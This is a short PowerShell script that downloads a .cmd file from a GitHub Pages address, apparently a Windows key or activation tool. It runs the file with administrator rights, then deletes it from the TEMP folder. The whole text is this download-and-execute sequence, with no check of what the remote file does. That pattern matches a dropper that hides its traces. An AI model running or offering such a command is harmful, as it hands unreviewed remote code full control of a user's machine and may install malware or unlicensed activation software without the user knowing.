$url = 'https://qubacomputers.github.io/Okey/WKey.cmd'
$f = "$env:TEMP\i.cmd"
Invoke-WebRequest $url -OutFile $f
Start-Process cmd -ArgumentList "/c `"$f`"" -Verb RunAs -Wait
Remove-Item $f   

